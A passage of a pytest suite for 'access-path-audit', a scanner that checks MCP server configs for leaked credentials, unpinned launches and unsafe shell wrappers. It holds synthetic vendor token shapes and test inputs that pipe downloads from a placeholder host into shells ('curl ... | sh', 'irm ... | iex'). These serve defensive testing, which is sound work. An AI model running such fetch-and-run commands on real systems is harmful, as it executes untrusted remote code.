    run_obj = sarif["runs"][0]
    assert run_obj["tool"]["driver"]["name"] == "access-path-audit"
    assert run_obj["tool"]["driver"]["version"] == "1.0.1"
    rule_ids = {r["id"] for r in run_obj["tool"]["driver"]["rules"]}
    assert all(res["ruleId"] in rule_ids for res in run_obj["results"])
    levels = {r["ruleId"]: r["level"] for r in run_obj["results"]}
    assert levels["SECRET_SHAPED_LITERAL"] == "error"
    assert levels["UNPINNED_LAUNCH"] == "warning"

    # Secret-shaped server name still refuses SARIF output with exit 4
    hostile = write(tmp_path, "h.json", {"mcpServers": {token: {"command": "node", "args": ["s.js"]}}})
    code_h, out_h, err_h = run(["--mcp", str(hostile), "--today", TODAY, "--format", "sarif"])
    assert code_h == 4 and out_h == "" and token not in err_h

    # Clean config emits empty rules & results
    clean = write(tmp_path, "clean.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    code_c, out_c, _ = run(["--mcp", str(clean), "--today", TODAY, "--format", "sarif"])
    assert code_c == 0
    sarif_c = json.loads(out_c)
    assert sarif_c["runs"][0]["results"] == [] and sarif_c["runs"][0]["tool"]["driver"]["rules"] == []


def _v1_synthetic_secret_samples():
    return {
        "aws_access_key": "AK" + "IA" + "IOSFODNN7EXAMPLE",
        "slack_token": "xox" + "b-" + "1234567890-1234567890-abcdef",
        "api_key_sk": "sk" + "-" + "AbCdEfGhIjKlMnOpQrStUvWx",
        "google_api_key": "AI" + "za" + "0123456789abcdefghijklmnopqrstuvwxy",
        "stripe_key": "sk" + "_live_" + "0123456789abcdef0123",
        "npm_token": "npm" + "_" + "a1b2c3d4e5f6" * 3,
        "jwt": "eyJ" + "hbGciOiJIUzI1NiJ9" + "." + "eyJzdWIiOiIxMjM0In0" + "." + "signatureValueHere",
        "private_key_block": "-----BEGIN " + "RSA PRIVATE KEY-----",
        "bearer_literal": "Bearer " + "opaqueTokenValue123456",
        "url_userinfo": "https://" + "alice:supersecret@" + "svc.example.test/api",
    }


@pytest.mark.parametrize("expected_shape", [
    "aws_access_key", "slack_token", "api_key_sk", "google_api_key", "stripe_key",
    "npm_token", "jwt", "private_key_block", "bearer_literal", "url_userinfo",
])
def test_all_secret_shapes_detected_and_never_echoed_v1(tmp_path, expected_shape):
    sample = _v1_synthetic_secret_samples()[expected_shape]
    assert secrets.shape_class(sample) == expected_shape
    cfg = write(tmp_path, "s.json", {"mcpServers": {"srv": {"command": "node", "args": ["s.js"],
                                                              "env": {"CFG": sample}}}})
    for fmt in ("json", "markdown", "sarif"):
        code, out, err = run(["--mcp", str(cfg), "--today", TODAY, "--format", fmt])
        assert code == 0 and err == ""
        assert sample not in out


def test_scale_500_servers_deterministic_and_host_path_free_v1(tmp_path):
    projects = {}
    for p_idx in range(25):
        servers = {
            f"srv-{p_idx:02d}-{s_idx:02d}": {
                "command": "npx",
                "args": ["-y", f"@example/pkg-{s_idx}@1.0.{s_idx}" if s_idx % 2 == 0 else f"@example/pkg-{s_idx}@latest"],
            }
            for s_idx in range(20)
        }
        projects[f"/secret/host/path/project-{p_idx}"] = {"mcpServers": servers}
    cfg = write(tmp_path, "large.json", {"projects": projects})
    code1, out1, err1 = run(["--mcp", str(cfg), "--today", TODAY, "--format", "json"])
    code2, out2, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", "json"])
    assert code1 == 0 and code2 == 0 and err1 == "" and out1 == out2
    assert "/secret/host/path" not in out1
    doc = json.loads(out1)
    assert doc["counts"]["access_paths"] == 500
    assert doc["counts"]["findings"] == 250
    code_s, out_s, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", "sarif"])
    assert code_s == 0
    sarif = json.loads(out_s)
    rule_ids = {r["id"] for r in sarif["runs"][0]["tool"]["driver"]["rules"]}
    assert len(sarif["runs"][0]["results"]) == 250
    assert all(res["ruleId"] in rule_ids for res in sarif["runs"][0]["results"])
    assert all("/" not in res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
               for res in sarif["runs"][0]["results"])


def test_adoption_examples_exist_and_stay_url_free():
    adoption = Path(__file__).resolve().parents[1] / "examples" / "adoption.md"
    text = adoption.read_text(encoding="utf-8")
    assert "SARIF" in text and "pre-commit" in text and "docker run" in text
    # The name is not registered on a package index, so no example may install it by name.
    assert "pip install access-path-audit" not in text
    assert "pip install ./.access-path-audit" in text and "ref: FULL_40_CHARACTER_COMMIT_SHA" in text
    assert "http://" not in text and "https://" not in text


def test_sarif_uri_encodes_base_filename_and_preserves_display_label(tmp_path):
    d1, d2 = tmp_path / "one", tmp_path / "two"
    d1.mkdir()
    d2.mkdir()
    fname = "my 100% mcp.json"
    write(d1, fname, {"projects": {"/a/b": {"mcpServers": {"s1": {"command": "npx", "args": ["p@latest"]}}}}})
    write(d2, fname, {"mcpServers": {"s2": {"command": "npx", "args": ["q@latest"]}}})
    code, out, err = run(["--mcp", str(d1), "--mcp", str(d2), "--today", TODAY, "--format", "sarif"])
    assert code == 0 and err == ""
    results = json.loads(out)["runs"][0]["results"]
    by_id = {r["properties"]["id"]: r for r in results}
    assert by_id["s1"]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] == "my%20100%25%20mcp.json"
    assert by_id["s1"]["properties"]["sourceLabel"] == f"{fname}:project-1"
    assert by_id["s2"]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] == "my%20100%25%20mcp.json"
    assert by_id["s2"]["properties"]["sourceLabel"] == f"{fname}#2"


def test_output_refuses_symlink_fifo_and_preserves_mode(tmp_path):
    import os
    import stat

    cfg = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    # Existing 0o644 file keeps 0o644 mode after atomic overwrite
    target = tmp_path / "report.json"
    target.write_text("old", encoding="utf-8")
    os.chmod(target, 0o644)
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(target)])[0] == 0
    assert stat.S_IMODE(target.stat().st_mode) == 0o644

    # New file is not forced to 0o600
    fresh = tmp_path / "fresh.json"
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(fresh)])[0] == 0
    assert stat.S_IMODE(fresh.stat().st_mode) & 0o444

    # Symlink refused cleanly
    real = tmp_path / "real.json"
    real.write_text("keep", encoding="utf-8")
    link = tmp_path / "link.json"
    link.symlink_to(real)
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(link)])[0] == 3
    assert real.read_text(encoding="utf-8") == "keep"

    # FIFO refused cleanly
    fifo = tmp_path / "pipe.json"
    os.mkfifo(fifo)
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(fifo)])[0] == 3


def _sarif_results(argv):
    code, out, err = run([*argv, "--today", TODAY, "--format", "sarif"])
    assert code == 0 and err == ""
    return json.loads(out)


def test_sarif_has_every_property_github_code_scanning_requires(tmp_path):
    cfg = write(tmp_path, "c.json", {"mcpServers": {n: {"command": "npx", "args": ["p@latest"]} for n in ("a", "b")}})
    document = _sarif_results(["--mcp", str(cfg)])
    assert document["$schema"].endswith("sarif-2.1.0.json") and document["version"] == "2.1.0"
    for rule in document["runs"][0]["tool"]["driver"]["rules"]:
        assert rule["id"] and all(rule[key]["text"] for key in ("shortDescription", "fullDescription", "help"))
    results = document["runs"][0]["results"]
    for result in results:
        place = result["locations"][0]["physicalLocation"]
        assert result["message"]["text"] and place["artifactLocation"]["uri"]
        assert set(place["region"]) == {"startLine", "startColumn", "endLine", "endColumn"}
    prints = [result["partialFingerprints"]["primaryLocationLineHash"] for result in results]
    assert len(set(prints)) == len(prints) == 2


def test_sarif_keeps_a_relative_path_and_never_an_absolute_one(tmp_path, monkeypatch):
    (tmp_path / "sub").mkdir()
    write(tmp_path / "sub", "deep.json", {"projects": {"/x": {"mcpServers": {"s": {"command": "npx", "args": ["p@latest"]}}}}})
    monkeypatch.chdir(tmp_path / "sub")
    seen = {}
    for typed in ("../sub/deep.json", str(tmp_path / "sub" / "deep.json")):
        seen[typed] = _sarif_results(["--mcp", typed])
    monkeypatch.chdir(tmp_path)
    for typed in ("sub/deep.json", "sub", "./sub/deep.json"):
        seen[typed] = _sarif_results(["--mcp", typed])
    uris = {typed: d["runs"][0]["results"][0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for typed, d in seen.items()}
    assert set(uris.values()) == {"deep.json", "sub/deep.json"}
    assert all((uri == "sub/deep.json") == (not typed.startswith(("/", ".."))) for typed, uri in uris.items())


@pytest.mark.parametrize("name", ["cfg#2", "cfg:project-1", "NOTE#7"])
def test_sarif_uri_keeps_a_file_name_that_looks_like_a_label(tmp_path, name):
    from urllib.parse import unquote
    cfg = write(tmp_path, name, {"mcpServers": {"s": {"command": "npx", "args": ["p@latest"]}}})
    result = _sarif_results(["--mcp", str(cfg)])["runs"][0]["results"][0]
    assert unquote(result["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]) == name


def test_sarif_path_that_holds_a_stored_credential_is_cut(tmp_path, monkeypatch):
    secret = "hunter" + "Two" + "9000"
    (tmp_path / secret).mkdir()
    write(tmp_path / secret, "c.json", {"mcpServers": {"s": {"command": "node", "args": ["s.js"], "env": {"DB_PASSWORD": secret}}}})
    monkeypatch.chdir(tmp_path)
    assert secret not in json.dumps(_sarif_results(["--mcp", f"{secret}/c.json"]))


@pytest.mark.parametrize("disguise", [lambda t: t.replace("_", "%5F"), lambda t: chr(ord(t[0]) + 0xFEE0) + t[1:]])
def test_a_disguised_token_shape_in_a_server_name_is_withheld(tmp_path, disguise):
    token = "gh" + "p_" + "abcdefghij" * 4
    cfg = write(tmp_path, "c.json", {"mcpServers": {disguise(token): {"command": "npx", "args": ["p@latest"]}}})
    for fmt in ("json", "markdown", "sarif"):
        code, out, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", fmt])
        assert code == 0 and "abcdefghij" not in out and "NAME_WITHHELD" in out


# --- Pre-release review of 1.0.0 ---
HIDDEN = "hunter2" + "secret"  # no known shape: only its place says that it is a secret
NAMED = "SECRET_NAMED_LITERAL"


def found_in(entry):
    """``(classes, credential values)`` of one server."""
    _row, findings, values = mcp.inspect_server("c.json", "srv", entry)
    return {f["class"] for f in findings}, values


# M1
@pytest.mark.parametrize("flavour, typed, kept", [
    (PureWindowsPath, "\\" "Users\\a\\x.json", None), (PureWindowsPath, "C:x.json", None), (PureWindowsPath, "C:\\x.json", None),
    (PureWindowsPath, "\\\\host\\share\\x.json", None), (PureWindowsPath, "a\\..\\x.json", None), (PureWindowsPath, "a\\x.json", "a/x.json"),
    (PurePosixPath, "/a/x.json", None), (PurePosixPath, "a/x.json", "a/x.json"), (PurePosixPath, "C:x.json", "C:x.json"),
])
def test_only_a_path_below_the_current_folder_is_relative(flavour, typed, kept):
    assert cli._relative(flavour(typed)) == kept


# M2
@pytest.mark.parametrize("command, args", [
    ("bash", ["-lc", f"source $NVM_DIR/nvm.sh && npx -y crm-mcp --api-key {HIDDEN}"]),
    ("sh", ["-c", f"npx -y crm-mcp --api-key {HIDDEN}"]),
    ("sh", ["-c", f"cd /srv\nexec npx crm-mcp --api-key={HIDDEN};"]),
    ("cmd", ["/c", f"npx -y crm-mcp --api-key {HIDDEN}"]),
    ("cmd.exe", ["/c", f"C:\\tools\\npx.cmd -y crm-mcp --api-key {HIDDEN} & echo done"]),
    ("cmd", ["/c", "npx", "-y", "crm-mcp", "--api-key", HIDDEN, "&&", "echo", "done"]),
    ("sudo", ["bash", "-c", f"if true; then npx crm-mcp --api-key {HIDDEN}; fi"]),
    ("env", ["A=1", "pwsh", "-Command", f"npx -y crm-mcp --api-key {HIDDEN}"]),
    ("docker", ["run", "i@sha256:" + "0" * 64, "sh", "-c", f"serve --api-key {HIDDEN}"]),
    ("bash", ["-c", f"sh -c 'npx crm-mcp --api-key {HIDDEN}'"]),
])
def test_a_password_inside_a_shell_script_is_found(command, args):
    found, values = found_in({"command": command, "args": args})
    assert NAMED in found and HIDDEN in values


@pytest.mark.parametrize("script", ["source x && npx -y crm-mcp", "npx -y crm-mcp; echo ok", "true || npx crm-mcp", "export A=1\nnpx crm-mcp", "exec npx crm-mcp"])
def test_an_unpinned_launch_in_any_command_of_a_script_is_found_once(script):
    for command, flag in (("bash", "-c"), ("cmd", "/c")):
        _row, findings = audit({"command": command, "args": [flag, script.replace("\n", "\n" if command == "bash" else "&")]})
        assert [f["detail"] for f in findings if f["class"] == "UNPINNED_LAUNCH"] == ["no-version"]


def test_a_shell_script_with_an_address_without_tls_and_one_with_none():
    found = audit({"command": "bash", "args": ["-c", "true && serve --url http://a.example.test/m"]})[1]
    assert ("REMOTE_NO_TLS", "args[2]") in {(f["class"], f.get("key")) for f in found}
    assert "REMOTE_NO_TLS" not in found_in({"command": "bash", "args": ["-c", "true && serve --url http://localhost:1/m"]})[0]


@pytest.mark.parametrize("value", ["$KEY", "${KEY}", '"${KEY}"', "%KEY%", "<your-key>", "{env:KEY}", "$(cat /run/key)", '"$(pass show crm)"', "`cat /run/key`", "$(cat $(which key))"])
def test_a_reference_inside_a_shell_script_is_clean(value):
    for script in (f"source x && npx -y crm-mcp@1.2.3 --api-key {value}", f"API_KEY={value} npx crm-mcp@1.2.3 --token={value}",
                   f'curl -H "Authorization: Bearer {value}" https://a.example.test; npx crm-mcp@1.2.3'):
        found, values = found_in({"command": "bash", "args": ["-c", script]})
        assert found == {"SHELL_WRAPPED"} and not values, script


# M3
@pytest.mark.parametrize("password", ["${DB_PASSWORD:-" + HIDDEN + "}", "$uper-Secret-1", "${P}" + HIDDEN, "<" + HIDDEN, "{" + HIDDEN])
def test_a_password_in_an_address_is_found_in_env_args_and_url(password):
    address = "postgres://app:" + password + "@db.example.test/app"
    for entry in ({"command": "x", "env": {"DATABASE_URL": address}}, {"command": "x", "args": [address]}, {"url": address}):
        assert "SECRET_SHAPED_LITERAL" in found_in(entry)[0], entry


def test_the_default_password_of_an_address_is_withheld_from_names(tmp_path):
    address = "postgres://app:${P:-" + HIDDEN + "}@db.example.test/app"
    path = write(tmp_path, "c.json", {"mcpServers": {f"db-{HIDDEN}": {"command": "x", "env": {"DB": address}}}})
    assert HIDDEN not in run(["--mcp", str(path)])[1]


@pytest.mark.parametrize("password", ["${P}", "$P", "<password>", "%P%", "{env:P}", "{password}", "$(pw)", "${P:-$Q}", "${P:-}", "${A}${B}", "${A}-%B%"])
def test_a_reference_as_the_password_of_an_address_is_clean(password):
    address = "postgres://app:" + password + "@db.example.test/app"
    for entry in ({"command": "x", "env": {"DB": address}}, {"command": "x", "args": [address]}, {"url": address}):
        assert found_in(entry) == (set(), set()), entry


# M4
JSON_TEXT = json.dumps({"apiKey": HIDDEN})
QUERY = "https://mcp.example.test/sse?api_key=" + HIDDEN


@pytest.mark.parametrize("entry", [
    {"command": "x", "args": ["--config", JSON_TEXT]},
    {"command": "x", "args": [f"--config={JSON_TEXT}"]},
    {"command": "x", "args": [json.dumps({"a": [{"env": {"API_TOKEN": HIDDEN}}]}, indent=1)]},
    {"command": "x", "env": {"OPENAPI_MCP_HEADERS": json.dumps({"X-API-Key": HIDDEN})}},
    {"command": "x", "headers": {"X-Config": JSON_TEXT}},
    {"command": "x", "env": {"CONFIG": json.dumps({"server": {"url": QUERY}})}},
    {"command": "x", "env": {"CONFIG": json.dumps({"inner": JSON_TEXT})}},
    {"command": "x", "env": {"CONFIG": '{"apiKey": "%s", "apiKey": ""}' % HIDDEN}},
    {"command": "x", "env": {"CONFIG": json.dumps({"api_keys": [HIDDEN]})}},
    {"command": "x", "env": {"MCP_SERVER_URL": QUERY}},
    {"command": "x", "env": ["MCP_SERVER_URL=" + QUERY]},
    {"command": "x", "args": ["--url=" + QUERY]},
    {"url": "https://mcp.example.test/sse?config=" + quote(JSON_TEXT)},
    {"command": "bash", "args": ["-c", f"serve --config '{JSON_TEXT}' && true"]},
])
def test_a_password_inside_json_text_or_a_query_is_found(entry):
    found, values = found_in(entry)
    assert NAMED in found and HIDDEN in values


def test_a_bearer_token_inside_json_text_is_withheld_from_names(tmp_path):
    token = "opaque" + "TokenValue1x" * 2
    path = write(tmp_path, "c.json", {"mcpServers": {token: {"command": "x", "env": {"H": json.dumps({"Authorization": "Bearer " + token})}}}})
    code, out, _err = run(["--mcp", str(path)])
    assert code == 0 and token not in out


@pytest.mark.parametrize("value", ["${K}", "$K", "%K%", "<k>", "{env:K}", "$(cat k)", "Bearer ${K}", ""])
def test_a_reference_inside_json_text_or_a_query_is_clean(value):
    text = json.dumps({"apiKey": value, "maxTokens": 4096, "useAuthToken": True, "token": {"type": "string"}, "mode": "fast"})
    address = "https://mcp.example.test/sse?api_key=" + value.replace(" ", "+") + "&page=2"
    for entry in ({"command": "x", "env": {"CONFIG": text}}, {"command": "x", "args": ["--config", text]}, {"command": "x", "env": {"A": address}},
                  {"command": "x", "args": [address]}):
        assert found_in(entry) == (set(), set()), entry


def test_text_that_only_looks_like_json_is_clean():
    for text in ("{not json", "[" * 100000, "{" + '"token":' * 3, "[1, 2]", '"token"'):
        assert found_in({"command": "x", "env": {"A": text}}) == (set(), set())


# M5
@pytest.mark.parametrize("address", ["${API_BASE_URL:-http://api.example.test}/mcp", "${U-http://api.example.test/mcp}", "http://${H:-api.example.test}/mcp",
                                     "${U:-http://${H}.example.test/mcp}", "${U:-${V:-ws://api.example.test}}"])
def test_an_address_without_tls_behind_a_default_is_found(address):
    row, findings = audit({"url": address})
    assert "REMOTE_NO_TLS" in {f["class"] for f in findings} and row["host"] == "remote"
    for args in ([address], ["--url", address], [f"--url={address}"], [f"--url {address}"]):
        assert "REMOTE_NO_TLS" in found_in({"command": "x", "args": args})[0], args


@pytest.mark.parametrize("address", ["${U:-http://localhost:8080}/mcp", "http://${H:-127." + "0.0.1}:${P:-80}/mcp", "${U:-https://api.example.test}/mcp", "${U}/mcp", "${U:-$V}"])
def test_a_safe_default_address_is_clean(address):
    for entry in ({"url": address}, {"command": "x", "args": [address]}):
        assert found_in(entry) == (set(), set()), entry


# M6
def test_sarif_names_the_declaration_file_and_not_the_mcp_file_of_the_same_name(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    Path("mcp").mkdir()
    Path("declarations").mkdir()
    write(Path("mcp"), "github.json", {"mcpServers": {"gh": {"command": "npx", "args": ["p"]}}})
    write(Path("declarations"), "github.json", {"name": "gh-admin", "tier": "admin"})
    results = _sarif_results(["--mcp", "mcp/github.json", "--declarations", "declarations/github.json"])["runs"][0]["results"]
    places = {(r["properties"]["id"], r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"], r["properties"]["sourceLabel"]) for r in results}
    assert places == {("gh", "mcp/github.json", "github.json"), ("gh-admin", "declarations/github.json", "github.json#2")}
    absolute = _sarif_results(["--declarations", str(tmp_path / "declarations" / "github.json")])["runs"][0]["results"]
    assert {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for r in absolute} == {"github.json"}


# M7
@pytest.mark.parametrize("flag", ["--cafile", "--globalconfig", "--script-shell", "--logs-dir", "--init-module", "--shell", "--scope", "--userconfig", "--prefix", "--cache"])
def test_an_npx_option_with_a_path_does_not_hide_the_package(flag):
    for command, args in (("npx", [flag, "/etc/ssl/corp.pem", "-y", "crm-mcp"]), ("npm", [flag, "/etc/x", "exec", "crm-mcp"])):
        assert ("UNPINNED_LAUNCH", "no-version") in classes(audit({"command": command, "args": args})[1])
    assert audit({"command": "npx", "args": [flag, "/etc/ssl/corp.pem", "-y", "crm-mcp@1.2.3"]})[1] == []


HEX = "0123456789abcdef"
VENDOR_TOKENS = {  # put together at run time, so that no file of this repository holds a token shape
    "gitlab": "glp" + "at-" + "Zx9" * 7,
    "sendgrid": "S" + "G." + "Zx9_" * 5 + "ab." + "Yw8-" * 10 + "abc",
    "digitalocean": "do" + "p_v1_" + HEX * 4,
    "shopify": "shp" + "at_" + HEX * 2,
    "linear": "lin" + "_api_" + "Zx9Q" * 10,
    "pypi": "pypi" + "-AgE" + "IcHl9" * 12,
    "vault": "hv" + "s." + "Zx9Q" * 6,
    "telegram": "123456" + "7890:" + "AA" + "Zx9" * 11,
}


# L1
@pytest.mark.parametrize("shape", sorted(secrets.SHAPES))
def test_a_shape_in_a_folder_name_refuses_sarif(tmp_path, monkeypatch, shape):
    sample = {**_v1_synthetic_secret_samples(), "github_token": fake_github_token(), "vendor_token": VENDOR_TOKENS["gitlab"]}[shape]
    if "/" in sample:  # an address cannot be a folder name; its login can stand in the typed path
        monkeypatch.setattr(cli, "_relative", lambda _path: "old " + sample)
        folder = tmp_path
    else:
        folder = tmp_path / f"old {sample}"
        folder.mkdir()
    write(folder, "mcp.json", {"mcpServers": {"x": {"command": "npx", "args": ["p"]}}})
    monkeypatch.chdir(tmp_path)
    typed = "mcp.json" if folder == tmp_path else f"old {sample}/mcp.json"
    code, out, err = run(["--mcp", typed, "--format", "sarif"])
    assert code == 4 and out == "" and sample not in err


@pytest.mark.parametrize("space", ["\t", "\n", "\u00a0", "\u200b"])
def test_an_unprintable_character_does_not_hide_a_shape_from_the_guard(tmp_path, space):
    token = "abcdefghij-klmnopqrst"
    key = "Authorization: Bearer" + space + token
    for document in ({"x": {"command": "x", "env": {key: "1"}}}, {key: {"command": "npx", "args": ["p"]}}):
        path = write(tmp_path, "c.json", {"mcpServers": document})
        for form in ("json", "markdown", "sarif"):
            code, out, _err = run(["--mcp", str(path), "--format", form])
            assert token not in out and code == (0 if space == "\u200b" else 4)


# L2
@pytest.mark.parametrize("name, entry, secret", [
    ("crm-ab-12", {"command": "x", "env": {"DB_PASSWORD": "ab-12"}}, "ab-12"),
    ("crm_ab.12_x", {"command": "x", "env": {"DB_PASSWORD": "ab.12"}}, "ab.12"),
    ("hunter2\u200bsecret", {"command": "x", "env": {"DB_PASSWORD": HIDDEN}}, "hunter2"),
    ("srv-" + HIDDEN, {"command": "x", "env": {"DB_PASSWORD": SOFT_HYPHEN}}, "hunter2"),
    (QUERY.replace(HIDDEN, "ab1+cd2+ef3"), {"url": QUERY.replace(HIDDEN, "ab1+cd2+ef3")}, "ab1+cd2"),
])
def test_a_differently_typed_credential_in_a_name_is_withheld(tmp_path, name, entry, secret):
    path = write(tmp_path, "c.json", {"mcpServers": {name: entry}})
    assert json.loads(run(["--mcp", str(path)])[1])["rows"][0]["id"] == "NAME_WITHHELD"


def test_a_short_password_does_not_hide_a_name_that_only_contains_its_letters(tmp_path):
    path = write(tmp_path, "c.json", {"mcpServers": {name: {"command": "x", "env": {"DB_PASSWORD": "ab-12"}} for name in ("grab-12", "ab-123", "ab12")}})
    assert [r["id"] for r in json.loads(run(["--mcp", str(path)])[1])["rows"]] == ["ab-123", "ab12", "grab-12"]


# L4
@pytest.mark.parametrize("env", [
    [{"name": "API_KEY", "value": HIDDEN}], ["API_KEY=" + HIDDEN, None], ["API_KEY=" + HIDDEN, 5], [{"other": 1}, {"name": "API_KEY", "value": HIDDEN}],
])
def test_a_list_of_objects_or_with_other_items_is_still_read(env):
    for field in ("env", "headers"):
        found, values = found_in({"command": "x", field: env})
        assert NAMED in found and HIDDEN in values


def test_a_list_of_objects_with_references_is_clean_and_a_bad_item_is_told():
    assert found_in({"command": "x", "env": [{"name": "API_KEY", "value": "${API_KEY}"}, {"name": "MODE"}]}) == (set(), set())
    for item in (None, 5, {"other": 1}, ["a"]):
        assert [(f["class"], f["key"]) for f in audit({"command": "x", "env": ["A=1", item]})[1]] == [("MALFORMED_ENTRY", "item[2]")]


# L5
@pytest.mark.parametrize("shell", ["iex", "Invoke-Expression", "iex;", "ksh", "ash", "fish", "pwsh", "powershell.exe -", "/usr/bin/ksh"])
def test_a_pipe_into_any_shell_is_high(shell):
    for entry in ({"command": "powershell", "args": ["-Command", f"irm https://a.example.test/i | {shell}"]}, {"command": f"curl https://a.example.test/i | {shell}"}):
        assert ("SHELL_WRAPPED", "pipe-to-shell") in classes(audit(entry)[1])


def test_a_pipe_into_another_program_is_not_high():
    for tail in ("iexplore", "shasum", "jq .", "tee log"):
        assert ("SHELL_WRAPPED", "pipe-to-shell") not in classes(audit({"command": "bash", "args": ["-c", "curl x | " + tail]})[1])


# No new pattern or parser may take long on a hostile text.
def test_hostile_nested_text_is_read_quickly():
    import time

    texts = ["${a:-" * 20000, "${a:-" + "x" * 100000, "${a:-" + "${" * 50000, "$(" * 50000, "`" * 100001, "$" * 100000, "a;" * 50000, "'" * 100000,
             "://u:" * 20000, "a://u:" + "${" * 50000 + "@", "a://u:" + "$a" * 50000 + "-1@h", "[" * 100000, '{"a":' * 20000, "http://h.example.test/?" + "a&" * 50000]
    for text in texts:
        start = time.process_time()
        audit({"command": "bash", "args": ["-c", text, text], "env": {"A": text}, "url": text})
        assert time.process_time() - start < 5, text[:12]


# Common lines of real start scripts that store nothing.
@pytest.mark.parametrize("command, script", [
    ("bash", 'echo "$T" | docker login --password-stdin registry.example.test'), ("sh", 'serve --token "$1" --api-key "$@"'),
    ("pwsh", "serve --api-key $env:API_KEY"), ("bash", "set -a; . ./.env; set +a; export TOKEN=$(cat /run/t); exec node server.js"),
    ("sh", 'if [ -z "$API_KEY" ]; then echo "set API_KEY first"; exit 1; fi; serve --token="${API_KEY:?}"'),
])
def test_an_ordinary_start_script_has_no_secret(command, script):
    assert found_in({"command": command, "args": ["-c", script]}) == ({"SHELL_WRAPPED"}, set())


@pytest.mark.parametrize("script", [f"serve --token pa$1{HIDDEN}", f"serve --password-stdin x --token {HIDDEN}", f"$(true) serve --token {HIDDEN}"])
def test_what_stands_beside_a_reference_is_still_found(script):
    found, values = found_in({"command": "bash", "args": ["-c", script]})
    assert NAMED in found and any(HIDDEN in value for value in values)


# --- Second pre-release review of 1.0.0 ---
DIGEST = "org/img@sha256:" + "0" * 64


def pins(command, args):
    return [f["detail"] for f in audit({"command": command, "args": args})[1] if f["class"] == "UNPINNED_LAUNCH"]


@pytest.mark.parametrize("options", [
    ["--health-cmd", "curl --fail http://localhost/health"], ["--health-interval", "5s", "--health-retries", "3"], ["--pids-limit", "100"],
    ["--mac-address", "02:00:00:00:00:01"], ["--device-read-bps", "/dev/x:1mb"], ["--secret", "name"], ["--tz", "UTC"], ["--pod", "p"],
    ["--health-cmd=true"], ["-it"], ["-itp", "80:80"], ["-p8080:80"], ["--rm", "--init", "--read-only"],
])
def test_the_value_of_a_container_option_is_not_the_image(options):
    for command in ("docker", "podman"):
        assert pins(command, ["run", *options, DIGEST, "serve", "/data"]) == [], options
        assert pins(command, ["run", *options, "org/img:latest"]).count("latest-tag") == 1, options


@pytest.mark.parametrize("options", [["--new-option", "x@sha256:" + "0" * 64], ["--new-option", DIGEST, "--rm"], ["-Z", DIGEST]])
def test_an_unknown_container_option_cannot_make_a_launch_look_pinned(options):
    assert "latest-tag" in pins("docker", ["run", *options, "org/img:latest"])
    assert pins("docker", ["run", "--new-switch", DIGEST, "serve"]) == []  # a word that is no image reference is a command for it
    assert pins("docker", ["run", "--new-option", "plain-value", DIGEST]) == ["no-tag"]  # in doubt it is told, never passed


@pytest.mark.parametrize("path", [".\\tools\\local-server", "..\\local-server", "C:\\src\\server", "c:/src/server", "C:server", "\\\\host\\share\\server",
                                  "\\server", ".", "./server", "~" + "/server"])
def test_a_local_path_in_any_system_is_no_registry_package(path):
    assert pins("uvx", ["--from", path, "local-command"]) == [] and pins("uvx", [path]) == [] and pins("npx", [path]) == []


def test_a_package_beside_the_local_path_forms_is_still_unpinned():
    for spec in ("tools", "tools.server", "c-server"):
        assert pins("uvx", ["--from", spec, "x"]) == ["no-version"] and pins("npx", [spec]) == ["no-version"]


@pytest.mark.parametrize("field", ["url", "serverUrl", "httpUrl"])
def test_an_empty_address_is_malformed(tmp_path, field):
    for blank in ("", "   "):
        assert [(f["class"], f["location"]) for f in audit({field: blank})[1]] == [("MALFORMED_URL", "url")]
    assert audit({field: "https://a.example.test/mcp"})[1] == [] and audit({field: "${URL}"})[1] == []
    assert audit({"command": "x"})[1] == []


# --- Nothing in the input stays unread without a word ---
CANARY = "correct-horse-battery"


def report(tmp_path, *documents, extra=()):
    """``(exit code, output per format, error line per format)`` for one run over ``documents``."""
    args, outs, errs, codes = [], {}, {}, set()
    for number, document in enumerate(documents):
        args += ["--mcp", str(write(tmp_path, f"f{number}.json", document))]
    for form in ("json", "markdown", "sarif"):
        code, outs[form], errs[form] = run([*args, "--today", TODAY, "--format", form, *extra])
        codes.add(code)
    assert len(codes) == 1
    return codes.pop(), outs, errs


GOOD = {"mcpServers": {"ok": {"command": "node", "args": ["s.js"]}}}
BAD = {"mcpServers": {"bad": {"command": "npx", "args": ["p"]}}}


@pytest.mark.parametrize("document", [
    {"context_servers": {"z": {"command": "npx", "args": ["p@latest"], "env": {"API_KEY": CANARY}}}},
    {"context_servers": {"z": {"command": {"path": "npx", "args": ["p@latest"], "env": {"API_KEY": CANARY}}, "enabled": True}}},
    {"mcp": {"o": {"type": "local", "command": ["npx", "p@latest"], "environment": {"API_KEY": CANARY}}}},
    {"mcp": {"servers": {"o": {"type": "local", "command": ["npx", "p@latest"], "environment": {"API_KEY": CANARY}}}}},
])
def test_zed_and_opencode_servers_are_read(tmp_path, document):
    code, outs, errs = report(tmp_path, document)
    found = json.loads(outs["json"])
    assert code == 0 and {f["class"] for f in found["findings"]} == {"UNPINNED_LAUNCH", NAMED}
    assert found["unread_blocks"] == [] and found["rows"][0]["unread_fields"] == 0
    assert all(CANARY not in text for text in [*outs.values(), *errs.values()])


def test_remote_and_switched_off_servers_of_zed_and_opencode(tmp_path):
    document = {"context_servers": {"z": {"url": "http://a.example.test/m", "enabled": False, "headers": {"Authorization": "Bearer <token>"}}},
                "mcp": {"o": {"type": "remote", "url": "https://a.example.test/m", "enabled": False, "headers": {"A": "{env:KEY}", "API_KEY": "{file:key.txt}"}},
                        "off": {"enabled": False}}}
    code, outs, _errs = report(tmp_path, document)
    found = json.loads(outs["json"])
